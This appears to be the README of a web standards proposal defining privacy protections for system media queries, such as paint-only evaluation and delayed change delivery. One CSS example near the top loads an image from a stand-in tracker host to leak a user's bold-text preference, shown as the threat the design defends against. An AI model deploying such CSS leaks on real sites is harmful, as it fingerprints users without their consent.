# Privacy protections for media features

The shared privacy model for the [system media queries](../). A style sheet can read a media feature without script
and report it to a server by loading a resource, so features about the user's system need protections that script
APIs don't. This spec defines them once, and each system media query spec says which it uses and why.

```css
/* The attack every system media feature has to survive: no script needed. */
@media (prefers-bold-text: bold) {
  body { background-image: url("https://tracker.example/collect?bold-text=1"); }
}
```

- **Protected evaluation.** Rules that depend on the feature can change only paint-only properties, such as `color`,
  `outline`, and `box-shadow`. Script, layout, resource loading, hit testing, and the accessibility tree all see the
  feature's observable value. The page's appearance adapts, and the page can't find out why. This is the model user
  agents already use for `:visited`. `opacity` and `filter` count too, on an element that is already a stacking
  context in every state (`isolation: isolate`, or `will-change: filter` for a filter). The polyfill can't check
  that for a rule, so it never paints these two.
- **The same work for every value.** The browser does the painted style's work whatever the user's value is, so a
  page can't time it.
- **Delayed change delivery.** A hidden document learns of a change when it becomes visible, which reveals nothing
  the `visibilitychange` event doesn't. A visible document learns of it after a random delay. Two documents can't be
  linked by the moment a value changed.
- **Frame-scoped exposure.** A Permissions Policy feature, allowed by default only for the top-level document and
  same-origin frames. Cross-origin frames see a restricted value unless the embedding page allows more.
- **Reduced-exposure contexts.** Private browsing modes with fingerprinting protection, contexts where the IP address
  is hidden, documents with script disabled for privacy reasons, and features the user turned off.

The spec also has the threat model (attackers, goals, and the channels a value leaks through) and the fingerprinting
arithmetic the other specs use: a setting that 1% of users turn on reveals 6.6 bits about each of them, even though
the average across all users is under 0.1 bits.

| Folder | Contents |
| --- | --- |
| [spec/](spec/) | The specification. [index.bs](spec/index.bs) is the Bikeshed source, and [index.html](spec/index.html) is the rendered spec. |
| [polyfill/](polyfill/) | The shared engine of the power saver, screen capture, and accessibility preferences polyfills: protected evaluation and delayed change delivery, with tests and notes on where it differs from the spec. |
| [demo/](demo/) | The Native demo (no polyfill). It checks the browser's own implementation of protected evaluation, with `screen-capture`, and shows the other protections where the browser has a feature that uses them. |
| [tests/](tests/) | Conformance tests in [web-platform-tests](https://web-platform-tests.org/) format, with a page that says what each one checks and how to run it. [REQUIREMENTS.md](tests/REQUIREMENTS.md) maps the spec to the tests, here and in the other proposals. |

The protections limit what a page can learn, and a polyfill is part of the page, so the polyfill can't keep anything
from the page. It shows how the mechanisms behave: what protected evaluation paints and lays out, and when delayed
changes arrive.

## License

This document and all associated files in the github project are licensed under [CC0](https://creativecommons.org/publicdomain/zero/1.0/) ![](https://licensebuttons.net/p/zero/1.0/80x15.png).
This means you can reuse, remix, or otherwise appropriate this project for your own use **without restriction**.
(The actual legal meaning can be found at the above link.)
Don't ask me for permission to use any part of this project, **just use it**.
I would appreciate attribution, but that is not required by the license.
